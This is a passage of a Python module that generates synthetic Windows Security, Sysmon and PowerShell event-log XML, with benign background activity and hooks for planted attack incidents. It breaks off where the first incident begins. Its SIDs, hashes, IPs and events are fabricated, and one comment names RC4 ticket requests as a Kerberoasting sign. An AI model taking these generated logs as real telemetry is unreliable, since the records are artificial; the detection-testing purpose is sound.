"""Windows Event Log XML emission module.

Emits XML <Event> elements in the shape of Windows Event Log exports (Security, Sysmon, ...).

Coverage:
  Security: 4624, 4625, 4634, 4688, 4720, 4724, 4728, 4740, 4756, 4672, 4768, 4769
  Sysmon:   1, 3, 5, 11, 22
  PowerShell: 4104

Each `make_<event>(rng, ts, ...)` returns an xml.etree.ElementTree.Element
that can be wrapped in <Events> via _utils.write_xml_gz.
"""
from __future__ import annotations

import math
import os
import random
import uuid
import xml.etree.ElementTree as ET
from concurrent.futures import ProcessPoolExecutor
from datetime import datetime, timedelta, timezone
from pathlib import Path

import _scenario as _s
import config
import _temporal
import _utils

EVENT_NS = "http://schemas.microsoft.com/win/2004/08/events/event"


# ─── Element helpers ───────────────────────────────────────────────────────

def _system(event_id: int, provider_name: str, provider_guid: str,
            ts: datetime, computer: str, version: int = 3,
            level: int = 0, keywords: str = "0x8020000000000000",
            channel: str = "Security",
            task: int = 12544) -> ET.Element:
    """Build the <System> element common to all events."""
    system = ET.Element("System")
    prov = ET.SubElement(system, "Provider")
    prov.set("Name", provider_name)
    prov.set("Guid", provider_guid)
    ET.SubElement(system, "EventID").text = str(event_id)
    ET.SubElement(system, "Version").text = str(version)
    ET.SubElement(system, "Level").text = str(level)
    ET.SubElement(system, "Task").text = str(task)
    ET.SubElement(system, "Opcode").text = "0"
    ET.SubElement(system, "Keywords").text = keywords
    tc = ET.SubElement(system, "TimeCreated")
    tc.set("SystemTime", _utils.iso8601(ts))
    ET.SubElement(system, "EventRecordID").text = str(int(ts.timestamp() * 1000) % 10_000_000)
    corr = ET.SubElement(system, "Correlation")
    corr.set("ActivityID", "{" + str(uuid.uuid4()) + "}")
    exec_el = ET.SubElement(system, "Execution")
    exec_el.set("ProcessID", "724")
    exec_el.set("ThreadID", "6936")
    ET.SubElement(system, "Channel").text = channel
    ET.SubElement(system, "Computer").text = computer
    ET.SubElement(system, "Security")
    return system


def _data(parent: ET.Element, name: str, value) -> None:
    d = ET.SubElement(parent, "Data")
    d.set("Name", name)
    if value is None or value == "":
        d.text = "-"
    else:
        d.text = str(value)


def _wrap(system: ET.Element, event_data: ET.Element,
          rendering_info: ET.Element | None = None) -> ET.Element:
    event = ET.Element("Event")
    event.set("xmlns", EVENT_NS)
    event.append(system)
    event.append(event_data)
    if rendering_info is not None:
        event.append(rendering_info)
    return event


def _rendering_info(level: str = "Information", task: str = "Logon",
                     keyword: str = "Audit Success",
                     message: str = "An account was successfully logged on.") -> ET.Element:
    ri = ET.Element("RenderingInfo")
    ri.set("Culture", "en-US")
    ET.SubElement(ri, "Message").text = message
    ET.SubElement(ri, "Level").text = level
    ET.SubElement(ri, "Task").text = task
    kws = ET.SubElement(ri, "Keywords")
    ET.SubElement(kws, "Keyword").text = keyword
    return ri


def _sysmon_message(header: str, event_data: ET.Element) -> str:
    """Render a Sysmon RenderingInfo.Message: a header line (e.g. ``Dns query:``)
    followed by each EventData field as ``Name: Value`` — mirrors how native
    Sysmon renders the human-readable message from the EventData payload."""
    lines = [header]
    for d in event_data:
        lines.append(f"{d.get('Name')}: {d.text}")
    return "\n".join(lines)


SECURITY_PROVIDER = ("Microsoft-Windows-Security-Auditing",
                     "{54849625-5478-4994-a5ba-3e3b0328c30d}")
SYSMON_PROVIDER = ("Microsoft-Windows-Sysmon",
                   "{5770385f-c22a-43e0-bf4c-06f5698ffbd9}")
POWERSHELL_PROVIDER = ("Microsoft-Windows-PowerShell",
                       "{a0c1853b-5c40-4b15-8766-3cf1c58f985a}")


# ─── Event factories ───────────────────────────────────────────────────────

def make_4624(rng, ts, user, endpoint, src_ip, logon_type=3, workstation="-"):
    """Security 4624: An account was successfully logged on."""
    system = _system(4624, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     keywords="0x8020000000000000")
    ed = ET.Element("EventData")
    _data(ed, "SubjectUserSid", "S-1-0-0")
    _data(ed, "SubjectUserName", "-")
    _data(ed, "SubjectDomainName", "-")
    _data(ed, "SubjectLogonId", "0x0")
    _data(ed, "TargetUserSid", user.sid)
    _data(ed, "TargetUserName", user.upn.split("@")[0])
    _data(ed, "TargetDomainName", user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "TargetLogonId", f"0x{rng.randrange(10_000_000):x}")
    _data(ed, "LogonType", str(logon_type))
    _data(ed, "LogonProcessName", "Kerberos")
    _data(ed, "AuthenticationPackageName", "Kerberos")
    _data(ed, "WorkstationName", workstation)
    _data(ed, "LogonGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "TransmittedServices", "-")
    _data(ed, "LmPackageName", "-")
    _data(ed, "KeyLength", "0")
    _data(ed, "ProcessId", "0x0")
    _data(ed, "ProcessName", "-")
    _data(ed, "IpAddress", src_ip)
    _data(ed, "IpPort", str(rng.randrange(1024, 65535)))
    _data(ed, "ImpersonationLevel", "%%1833")
    return _wrap(system, ed, _rendering_info())


def make_4625(rng, ts, user, endpoint, src_ip, failure_reason_code="0xC000006A"):
    """Security 4625: An account failed to log on."""
    system = _system(4625, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     keywords="0x8010000000000000")   # Audit Failure
    ed = ET.Element("EventData")
    _data(ed, "SubjectUserSid", "S-1-0-0")
    _data(ed, "SubjectUserName", "-")
    _data(ed, "SubjectDomainName", "-")
    _data(ed, "TargetUserSid", "S-1-0-0")
    _data(ed, "TargetUserName", user.upn.split("@")[0])
    _data(ed, "TargetDomainName", user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "Status", "0xC000006D")
    _data(ed, "FailureReason", "%%2313")
    _data(ed, "SubStatus", failure_reason_code)
    _data(ed, "LogonType", "3")
    _data(ed, "IpAddress", src_ip)
    _data(ed, "IpPort", str(rng.randrange(1024, 65535)))
    _data(ed, "AuthenticationPackageName", "NTLM")
    _data(ed, "WorkstationName", "-")
    return _wrap(system, ed, _rendering_info(
        keyword="Audit Failure",
        message="An account failed to log on."))


def make_4688(rng, ts, user, endpoint, image=r"C:\Windows\System32\cmd.exe",
              command_line="cmd.exe", parent_image=r"C:\Windows\explorer.exe"):
    """Security 4688: A new process has been created."""
    system = _system(4688, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn)
    ed = ET.Element("EventData")
    _data(ed, "SubjectUserSid", user.sid)
    _data(ed, "SubjectUserName", user.upn.split("@")[0])
    _data(ed, "SubjectDomainName", user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "SubjectLogonId", f"0x{rng.randrange(10_000_000):x}")
    _data(ed, "NewProcessId", f"0x{rng.randrange(0xffff):x}")
    _data(ed, "NewProcessName", image)
    _data(ed, "TokenElevationType", "%%1936")
    _data(ed, "ProcessId", f"0x{rng.randrange(0xffff):x}")
    _data(ed, "CommandLine", command_line)
    _data(ed, "TargetUserSid", "S-1-0-0")
    _data(ed, "TargetUserName", "-")
    _data(ed, "TargetDomainName", "-")
    _data(ed, "TargetLogonId", "0x0")
    _data(ed, "ParentProcessName", parent_image)
    return _wrap(system, ed, _rendering_info(task="Process Creation",
                                              message="A new process has been created."))


def make_4634(rng, ts, user, endpoint, logon_type=3):
    """Security 4634: An account was logged off."""
    system = _system(4634, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     task=12545)
    ed = ET.Element("EventData")
    _data(ed, "TargetUserSid", user.sid)
    _data(ed, "TargetUserName", user.upn.split("@")[0])
    _data(ed, "TargetDomainName", user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "TargetLogonId", f"0x{rng.randrange(10_000_000):x}")
    _data(ed, "LogonType", str(logon_type))
    return _wrap(system, ed, _rendering_info(task="Logoff",
                                             message="An account was logged off."))


def make_4720(rng, ts, actor, target_user, endpoint):
    """Security 4720: A user account was created."""
    system = _system(4720, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     task=13824)
    ed = ET.Element("EventData")
    _data(ed, "TargetUserName", target_user.upn.split("@")[0])
    _data(ed, "TargetDomainName", target_user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "TargetSid", target_user.sid)
    _data(ed, "SubjectUserSid", actor.sid)
    _data(ed, "SubjectUserName", actor.upn.split("@")[0])
    _data(ed, "SubjectDomainName", actor.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "SubjectLogonId", f"0x{rng.randrange(10_000_000):x}")
    return _wrap(system, ed, _rendering_info(task="User Account Management",
                                              message="A user account was created."))


def make_4724(rng, ts, actor, target_user, endpoint):
    """Security 4724: An attempt was made to reset an account's password."""
    system = _system(4724, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     task=13824)
    ed = ET.Element("EventData")
    _data(ed, "TargetUserName", target_user.upn.split("@")[0])
    _data(ed, "TargetDomainName", target_user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "TargetSid", target_user.sid)
    _data(ed, "SubjectUserSid", actor.sid)
    _data(ed, "SubjectUserName", actor.upn.split("@")[0])
    _data(ed, "SubjectDomainName", actor.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "SubjectLogonId", f"0x{rng.randrange(10_000_000):x}")
    return _wrap(system, ed, _rendering_info(task="User Account Management",
                                              message="An attempt was made to reset an account's password."))


def make_4740(rng, ts, target_user, endpoint):
    """Security 4740: A user account was locked out."""
    system = _system(4740, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     task=13824)
    ed = ET.Element("EventData")
    _data(ed, "TargetUserName", target_user.upn.split("@")[0])
    _data(ed, "TargetDomainName", target_user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "TargetSid", target_user.sid)
    _data(ed, "SubjectUserSid", "S-1-5-18")
    _data(ed, "SubjectUserName", endpoint.hostname + "$")
    _data(ed, "SubjectDomainName", "WORKGROUP")
    _data(ed, "SubjectLogonId", "0x3e7")
    return _wrap(system, ed, _rendering_info(task="User Account Management",
                                              message="A user account was locked out."))


def _kerberos_user(user) -> tuple[str, str]:
    """(TargetUserName, TargetDomainName) as a DC writes them for Kerberos events."""
    local, domain = user.upn.split("@")
    return local, domain.upper()


def make_4768(rng, ts, user, dc, src_ip, encryption_type="0x12", status="0x0"):
    """Security 4768: A Kerberos authentication ticket (TGT) was requested. Logged on the DC."""
    system = _system(4768, *SECURITY_PROVIDER, ts=ts, computer=dc.fqdn, task=14339,
                     keywords="0x8020000000000000" if status == "0x0" else "0x8010000000000000")
    name, domain = _kerberos_user(user)
    ed = ET.Element("EventData")
    _data(ed, "TargetUserName", name)
    _data(ed, "TargetDomainName", domain)
    _data(ed, "TargetSid", user.sid)
    _data(ed, "ServiceName", "krbtgt")
    _data(ed, "ServiceSid", "S-1-5-21-1465912304-2414743985-1337384068-502")
    _data(ed, "TicketOptions", "0x40810010")
    _data(ed, "Status", status)
    _data(ed, "TicketEncryptionType", encryption_type)
    _data(ed, "PreAuthType", "2")
    _data(ed, "IpAddress", "::ffff:" + src_ip)
    _data(ed, "IpPort", str(rng.randrange(49152, 65535)))
    _data(ed, "CertIssuerName", "")
    _data(ed, "CertSerialNumber", "")
    _data(ed, "CertThumbprint", "")
    return _wrap(system, ed, _rendering_info(task="Kerberos Authentication Service",
                                              message="A Kerberos authentication ticket (TGT) was requested."))


def make_4769(rng, ts, user, dc, src_ip, service_name, encryption_type="0x12", status="0x0"):
    """Security 4769: A Kerberos service ticket was requested. Logged on the DC.

    TicketEncryptionType 0x12 is AES256; 0x17 is RC4-HMAC (Kerberoasting asks for RC4 tickets).
    """
    system = _system(4769, *SECURITY_PROVIDER, ts=ts, computer=dc.fqdn, task=14337,
                     keywords="0x8020000000000000" if status == "0x0" else "0x8010000000000000")
    name, domain = _kerberos_user(user)
    ed = ET.Element("EventData")
    _data(ed, "TargetUserName", f"{name}@{domain}")
    _data(ed, "TargetDomainName", domain)
    _data(ed, "ServiceName", service_name)
    _data(ed, "ServiceSid", f"S-1-5-21-1465912304-2414743985-1337384068-{rng.randrange(2000, 9000)}")
    _data(ed, "TicketOptions", "0x40810000")
    _data(ed, "TicketEncryptionType", encryption_type)
    _data(ed, "IpAddress", "::ffff:" + src_ip)
    _data(ed, "IpPort", str(rng.randrange(49152, 65535)))
    _data(ed, "Status", status)
    _data(ed, "LogonGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "TransmittedServices", "-")
    return _wrap(system, ed, _rendering_info(task="Kerberos Service Ticket Operations",
                                              message="A Kerberos service ticket was requested."))


def _make_group_member_event(rng, ts, actor, member, group_name, endpoint, event_id, task_msg):
    """Shared builder for 4728 (global) / 4756 (universal) group membership."""
    system = _system(event_id, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     task=13826)
    ed = ET.Element("EventData")
    # Real 4728/4756 events carry both the member's account name (MemberName)
    # and SID (MemberSid). Leaving MemberName="-" forces the OCSF
    # group_management.user.name to resolve to "-" (member only identifiable
    # by SID), so populate it with the member's account name.
    _data(ed, "MemberName", member.upn.split("@")[0])
    _data(ed, "MemberSid", member.sid)
    _data(ed, "TargetUserName", group_name)
    _data(ed, "TargetDomainName", actor.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "TargetSid", "S-1-5-21-1465912304-2414743985-1337384068-5001")
    _data(ed, "SubjectUserSid", actor.sid)
    _data(ed, "SubjectUserName", actor.upn.split("@")[0])
    _data(ed, "SubjectDomainName", actor.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "SubjectLogonId", f"0x{rng.randrange(10_000_000):x}")
    return _wrap(system, ed, _rendering_info(task="Security Group Management",
                                             message=task_msg))


def make_4728(rng, ts, actor, member, group_name, endpoint):
    """Security 4728: A member was added to a security-enabled global group."""
    return _make_group_member_event(rng, ts, actor, member, group_name, endpoint,
                                     4728, "A member was added to a security-enabled global group.")


def make_4756(rng, ts, actor, member, group_name, endpoint):
    """Security 4756: A member was added to a security-enabled universal group."""
    return _make_group_member_event(rng, ts, actor, member, group_name, endpoint,
                                     4756, "A member was added to a security-enabled universal group.")


def make_4672(rng, ts, user, endpoint):
    """Security 4672: Special privileges assigned to new logon."""
    system = _system(4672, *SECURITY_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     task=12548)
    ed = ET.Element("EventData")
    _data(ed, "SubjectUserSid", user.sid)
    _data(ed, "SubjectUserName", user.upn.split("@")[0])
    _data(ed, "SubjectDomainName", user.upn.split("@")[1].split(".")[0].upper())
    _data(ed, "SubjectLogonId", f"0x{rng.randrange(10_000_000):x}")
    _data(ed, "PrivilegeList", "SeSecurityPrivilege\n\t\t\tSeTakeOwnershipPrivilege")
    return _wrap(system, ed, _rendering_info(task="Special Logon",
                                              message="Special privileges assigned to new logon."))


def make_sysmon_1(rng, ts, user, endpoint, command_line, image,
                   parent_image=r"C:\Windows\System32\cmd.exe"):
    """Sysmon EID 1: Process Create."""
    system = _system(1, *SYSMON_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     channel="Microsoft-Windows-Sysmon/Operational",
                     keywords="0x8000000000000000", task=1)
    ed = ET.Element("EventData")
    _data(ed, "RuleName", "-")
    _data(ed, "UtcTime", _utils.iso8601(ts).replace("T", " ").rstrip("Z")[:23])
    _data(ed, "ProcessGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "ProcessId", str(rng.randrange(1000, 65535)))
    _data(ed, "Image", image)
    _data(ed, "FileVersion", "10.0.19041.1")
    _data(ed, "Description", Path(image).stem)
    _data(ed, "Product", "Microsoft Windows Operating System")
    _data(ed, "Company", "Microsoft Corporation")
    _data(ed, "OriginalFileName", Path(image).name)
    _data(ed, "CommandLine", command_line)
    _data(ed, "CurrentDirectory", "C:\\Users\\" + user.upn.split("@")[0] + "\\")
    _data(ed, "User", user.upn.split("@")[1].split(".")[0].upper() + "\\" + user.upn.split("@")[0])
    _data(ed, "LogonGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "LogonId", f"0x{rng.randrange(10_000_000):x}")
    _data(ed, "TerminalSessionId", "1")
    _data(ed, "IntegrityLevel", "Medium")
    _data(ed, "Hashes", "SHA256=" + "".join(f"{rng.randrange(16):x}" for _ in range(64)))
    _data(ed, "ParentProcessGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "ParentProcessId", str(rng.randrange(1000, 65535)))
    _data(ed, "ParentImage", parent_image)
    _data(ed, "ParentCommandLine", parent_image)
    return _wrap(system, ed, _rendering_info(level="Information",
                                              task="Process Create (rule: ProcessCreate)",
                                              keyword="-",
                                              message=_sysmon_message("Process Create:", ed)))


def make_sysmon_3(rng, ts, user, endpoint, dst_ip, dst_port, image=r"C:\Windows\System32\svchost.exe"):
    """Sysmon EID 3: Network connection detected."""
    system = _system(3, *SYSMON_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     channel="Microsoft-Windows-Sysmon/Operational",
                     keywords="0x8000000000000000", task=3)
    ed = ET.Element("EventData")
    _data(ed, "RuleName", "-")
    _data(ed, "UtcTime", _utils.iso8601(ts).replace("T", " ").rstrip("Z")[:23])
    _data(ed, "ProcessGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "ProcessId", str(rng.randrange(1000, 65535)))
    _data(ed, "Image", image)
    _data(ed, "User", user.upn.split("@")[1].split(".")[0].upper() + "\\" + user.upn.split("@")[0])
    _data(ed, "Protocol", "tcp")
    _data(ed, "Initiated", "true")
    _data(ed, "SourceIsIpv6", "false")
    _data(ed, "SourceIp", endpoint.ip)
    _data(ed, "SourcePort", str(rng.randrange(50000, 65535)))
    _data(ed, "DestinationIsIpv6", "false")
    _data(ed, "DestinationIp", dst_ip)
    _data(ed, "DestinationPort", str(dst_port))
    return _wrap(system, ed, _rendering_info(level="Information",
                                              task="Network connection detected (rule: NetworkConnect)",
                                              keyword="-",
                                              message=_sysmon_message("Network connection detected:", ed)))


def make_sysmon_11(rng, ts, user, endpoint, target_filename, image=r"C:\Windows\explorer.exe"):
    """Sysmon EID 11: File create."""
    system = _system(11, *SYSMON_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     channel="Microsoft-Windows-Sysmon/Operational",
                     keywords="0x8000000000000000", task=11)
    ed = ET.Element("EventData")
    _data(ed, "RuleName", "-")
    _data(ed, "UtcTime", _utils.iso8601(ts).replace("T", " ").rstrip("Z")[:23])
    _data(ed, "ProcessGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "ProcessId", str(rng.randrange(1000, 65535)))
    _data(ed, "Image", image)
    _data(ed, "TargetFilename", target_filename)
    _data(ed, "CreationUtcTime", _utils.iso8601(ts).replace("T", " ").rstrip("Z")[:23])
    _data(ed, "User", user.upn.split("@")[1].split(".")[0].upper() + "\\" + user.upn.split("@")[0])
    return _wrap(system, ed, _rendering_info(level="Information",
                                              task="File created (rule: FileCreate)",
                                              keyword="-",
                                              message=_sysmon_message("File created:", ed)))


def _sysmon_query_results(rng):
    """Realistic Sysmon EID 22 QueryResults: optional CNAME(s) followed by A
    records, ';'-separated with a trailing ';' (native Sysmon formatting,
    e.g. ``type:  5 e1.akamaiedge.net;23.45.67.89;``)."""
    parts = []
    if rng.random() < 0.4:
        parts.append(f"type:  5 {rng.choice(['edge', 'cdn', 'lb', 'star'])}"
                     f"-{rng.randrange(1000)}.akamaiedge.net")
    for _ in range(rng.randint(1, 3)):
        parts.append(f"{rng.randrange(11, 223)}.{rng.randrange(0, 255)}."
                     f"{rng.randrange(0, 255)}.{rng.randrange(1, 254)}")
    return ";".join(parts) + ";"


def make_sysmon_22(rng, ts, user, endpoint, query_name, image=r"C:\Windows\System32\svchost.exe"):
    """Sysmon EID 22: DNS query."""
    system = _system(22, *SYSMON_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     channel="Microsoft-Windows-Sysmon/Operational",
                     keywords="0x8000000000000000", task=22)
    ed = ET.Element("EventData")
    _data(ed, "RuleName", "-")
    _data(ed, "UtcTime", _utils.iso8601(ts).replace("T", " ").rstrip("Z")[:23])
    _data(ed, "ProcessGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "ProcessId", str(rng.randrange(1000, 65535)))
    _data(ed, "QueryName", query_name)
    _data(ed, "QueryStatus", "0")
    _data(ed, "QueryResults", _sysmon_query_results(rng))
    _data(ed, "Image", image)
    _data(ed, "User", user.upn.split("@")[1].split(".")[0].upper() + "\\" + user.upn.split("@")[0])
    return _wrap(system, ed, _rendering_info(level="Information",
                                              task="Dns query (rule: DnsQuery)",
                                              keyword="-",
                                              message=_sysmon_message("Dns query:", ed)))


def make_sysmon_5(rng, ts, user, endpoint, image=r"C:\Windows\System32\cmd.exe"):
    """Sysmon EID 5: Process terminated."""
    system = _system(5, *SYSMON_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     channel="Microsoft-Windows-Sysmon/Operational",
                     keywords="0x8000000000000000", task=5)
    ed = ET.Element("EventData")
    _data(ed, "RuleName", "-")
    _data(ed, "UtcTime", _utils.iso8601(ts).replace("T", " ").rstrip("Z")[:23])
    _data(ed, "ProcessGuid", "{" + str(uuid.uuid4()) + "}")
    _data(ed, "ProcessId", str(rng.randrange(1000, 65535)))
    _data(ed, "Image", image)
    _data(ed, "User", user.upn.split("@")[1].split(".")[0].upper() + "\\" + user.upn.split("@")[0])
    return _wrap(system, ed, _rendering_info(level="Information",
                                              task="Process terminated (rule: ProcessTerminate)",
                                              keyword="-",
                                              message=_sysmon_message("Process terminated:", ed)))


def make_powershell_4104(rng, ts, user, endpoint, script_block):
    """PowerShell 4104: Script block logging."""
    system = _system(4104, *POWERSHELL_PROVIDER, ts=ts, computer=endpoint.fqdn,
                     channel="Microsoft-Windows-PowerShell/Operational",
                     keywords="0x0", task=2,
                     level=5)
    ed = ET.Element("EventData")
    _data(ed, "MessageNumber", "1")
    _data(ed, "MessageTotal", "1")
    _data(ed, "ScriptBlockText", script_block)
    _data(ed, "ScriptBlockId", str(uuid.uuid4()))
    _data(ed, "Path", "")
    return _wrap(system, ed, _rendering_info(level="Verbose",
                                              task="Execute a Remote Command",
                                              keyword="None",
                                              message=f"Creating Scriptblock text (1 of 1):\n{script_block}"))


# ─── Top-level generate() entry point ──────────────────────────────────────

def generate(mode: str, t0: datetime, cast: _s.Cast, target_events: int,
             seed: int) -> list[str]:
    """Generate ~target_events of Windows event data and stream-write them.

    Background chunks are produced in parallel via a ProcessPoolExecutor
    (one worker per CPU core, capped by chunk count). Scripted incidents
    stay on the driver because they're small and require the shared cast.
    Returns the list of file paths written.
    """
    import config
    rng = _utils.make_rng(seed)
    out_root = Path(config.VOLUME_BASE) / config.SOURCE_DIRS["windows_events_xml"]

    if mode == "seed":
        window_start = t0 - timedelta(days=config.SEED_HISTORY_DAYS)
    elif mode == "stream":
        window_start = t0 - timedelta(hours=config.STREAM_WINDOW_HOURS)
    else:
        raise ValueError(f"unknown mode: {mode}")
    window_seconds = (t0 - window_start).total_seconds()
    run_id = _utils.run_id(t0)

    paths: list[str] = []

    # 1. Scripted incidents — driver, batch_idx=0; only shard 0 writes them, so only shard 0 builds them.
    if _utils.first_shard():
        incident_events: list[tuple[datetime, ET.Element]] = []
        if config.PLANT_INCIDENTS:
            incident_events.extend(_emit_incident_a(rng, t0, cast))
        if config.PLANT_INCIDENTS:
            incident_events.extend(_emit_incident_g(rng, t0, cast))
        if config.PLANT_INCIDENTS:
            incident_events.extend(_emit_incident_h(rng, t0, cast))
        incident_events.extend(_emit_incident_d_baseline(rng, window_start, t0, cast, count=200))
        if config.PLANT_INCIDENTS:
            incident_events.extend(_emit_incident_e_ioc(rng, window_start, t0, cast, count=120))
        if config.PLANT_INCIDENTS:
            incident_events.extend(_emit_incident_f_exfil(rng, window_start, t0, cast, count=250))
        incident_events.extend(_emit_account_lifecycle(rng, window_start, t0, cast))
        if incident_events:
            paths.extend(_write_xml_batch(incident_events, out_root, seed, run_id, 0))
            incident_events = None  # free

    # 2. Background — parallelize across processes.
    chunk_size = config.GEN_CHUNK_SIZE
    if target_events <= 0:
        return paths
    num_chunks = math.ceil(target_events / chunk_size)

    chunk_specs: list[tuple] = []
    remaining = target_events
    for i in range(num_chunks):
        batch_size = min(chunk_size, remaining)
        chunk_specs.append((seed, run_id, i + 1, batch_size, window_start,
                            window_seconds, str(out_root), cast))
        remaining -= batch_size

    max_workers = config.GEN_MAX_WORKERS
    if max_workers is None:
        max_workers = os.cpu_count() or 1
    chunk_specs = _utils.shard_of(chunk_specs)   # this task's chunks (config.SHARD of config.SHARDS)
    effective_workers = max(1, min(max_workers, len(chunk_specs)))

    if effective_workers == 1:
        for spec in chunk_specs:
            paths.extend(_generate_chunk(spec))
    else:
        with ProcessPoolExecutor(max_workers=effective_workers) as ex:
            for chunk_paths in ex.map(_generate_chunk, chunk_specs):
                paths.extend(chunk_paths)

    return paths


def _generate_chunk(spec) -> list[str]:
    """Worker entry point. Generates one chunk's events and writes them.

    Runs in a child process when the pool is active; called inline otherwise.
    Spec: (seed, run_id, batch_idx, batch_size, window_start, window_seconds,
           out_root_str, cast). Returns the list of paths written.
    """
    seed, run_id, batch_idx, batch_size, window_start, window_seconds, out_root_str, cast = spec
    # Distinct sub-seed per chunk so events differ across chunks while staying
    # deterministic for a given (seed, batch_idx).
    sub_rng = _utils.make_rng(seed * 1_000_003 + batch_idx * 9973)
    sampler = _temporal.sampler_for(window_start,
                                     window_start + timedelta(seconds=window_seconds),
                                     base_seed=seed)
    batch: list[tuple[datetime, ET.Element]] = []
    for _ in range(batch_size):
        ts = sampler.sample(sub_rng)
        batch.append(_make_random_background(sub_rng, ts, cast))
    return _write_xml_batch(batch, Path(out_root_str), seed, run_id, batch_idx)


def windows_group(event: ET.Element) -> str:
    """The folder (and datasource) of an event: see config.WINDOWS_SECURITY_PROVIDER."""
    import config
    system = event.find("System")
    provider = system.find("Provider").get("Name")
    if system.findtext("Channel") == "Security" or provider == config.WINDOWS_SECURITY_PROVIDER:
        return "security"
    if provider == config.WINDOWS_SYSMON_PROVIDER:
        return "sysmon"
    return "other"


@_utils.parallel_writes()
def _write_xml_batch(events: list[tuple[datetime, ET.Element]],
                     out_root: Path, seed: int, run_id: str,
                     batch_idx: int) -> list[str]:
    """Bucket a batch by group (windows_group) and date and call write_xml_chunked per bucket.

    File naming:
        <out_root>/<group>/<YYYY-MM-DD>/batch-<seed>-<run_id>-<batch_idx>-<chunk>.xml
    The run_id keeps stream runs from overwriting seed files in overlap dates.
    """
    by_date: dict[tuple[str, str], list[ET.Element]] = {}
    for ts, el in events:
        by_date.setdefault((windows_group(el), ts.strftime("%Y-%m-%d")), []).append(el)
    paths: list[str] = []
    for (group, date_str), els in sorted(by_date.items()):
        day_dir = str(out_root / group / date_str)
        paths.extend(_utils.write_xml_chunked(
            els, day_dir,
            prefix=f"batch-{seed:06d}-{run_id}-{batch_idx:05d}",
            chunk_size=1000,
        ))
    return paths


def _make_random_background(rng, ts, cast) -> tuple[datetime, ET.Element]:
    """Pick a random Windows event type and emit a benign instance."""
    import config
    # Host->host / admin->server logon (gives the graph lateral structure).
    if rng.random() < config.BACKGROUND_HOST_TO_HOST_PROB and cast.servers:
        actor = rng.choice(cast.admin_users) if cast.admin_users else rng.choice(cast.users)
        src = rng.choice(cast.endpoints)
        dst = rng.choice(cast.servers)
        return ts, make_4624(rng, ts, actor, dst, src_ip=src.ip,
                             logon_type=3, workstation=src.hostname)
    weights = [(0.22, "4624"), (0.05, "4625"), (0.15, "4688"), (0.05, "4634"),
               (0.15, "sysmon1"), (0.10, "sysmon3"), (0.10, "sysmon11"),
               (0.05, "sysmon22"), (0.05, "4672"), (0.03, "4768"), (0.05, "4769")]
    r = rng.random()
    cum = 0
    choice = "4624"
    for w, c in weights:
        cum += w
        if r < cum:
            choice = c
            break
    user = rng.choice(cast.users)
    same_dept = [ep for ep in cast.endpoints
                 if cast.endpoint_department.get(ep.hostname) == cast.user_department.get(user.upn)]
    endpoint = rng.choice(same_dept) if same_dept and rng.random() < 0.8 else rng.choice(cast.endpoints)
    if choice == "4624":
        return ts, make_4624(rng, ts, user, endpoint, "10.4.1.50")
    elif choice == "4625":
        return ts, make_4625(rng, ts, user, endpoint, "10.4.1.50")
    elif choice == "4688":
        return ts, make_4688(rng, ts, user, endpoint)
    elif choice == "4634":
        return ts, make_4634(rng, ts, user, endpoint)
    elif choice == "4672":
        return ts, make_4672(rng, ts, user, endpoint)
    elif choice in ("4768", "4769") and cast.crown_jewel is not None:
        # Kerberos tickets for the user's endpoint, logged on the DC (AES only; RC4 is incident G).
        if choice == "4768":
            return ts, make_4768(rng, ts, user, cast.crown_jewel, src_ip=endpoint.ip)
        srv = rng.choice(cast.servers) if cast.servers else cast.crown_jewel
        svc = rng.choice(["cifs", "host", "http", "ldap"]) + "/" + srv.fqdn
        return ts, make_4769(rng, ts, user, cast.crown_jewel, src_ip=endpoint.ip, service_name=svc)
    elif choice == "sysmon1":
        return ts, make_sysmon_1(rng, ts, user, endpoint,
                                  command_line="cmd.exe /c whoami",
                                  image=r"C:\Windows\System32\cmd.exe")
    elif choice == "sysmon3":
        return ts, make_sysmon_3(rng, ts, user, endpoint,
                                  dst_ip=f"10.4.{rng.randrange(1, 255)}.{rng.randrange(1, 255)}",
                                  dst_port=rng.choice([80, 443, 53, 22]))
    elif choice == "sysmon11":
        return ts, make_sysmon_11(rng, ts, user, endpoint,
                                   target_filename=_s.random_created_file(rng, user.upn.split('@')[0]))
    elif choice == "sysmon22":
        return ts, make_sysmon_22(rng, ts, user, endpoint,
                                   query_name=f"server{rng.randrange(20)}.example.com")
    else:
        return ts, make_4624(rng, ts, user, endpoint, "10.4.1.50")


def _emit_incident_a(rng, t0, cast) -> list[tuple[datetime, ET.Element]]:
    """Incident A: alice's suspicious login + 1h of follow-up activity."""
    anchor = _s.incident_anchor("A", t0)
    out: list[tuple[datetime, ET.Element]] = []
    win = cast.win_ep05
    # 4624 alice login
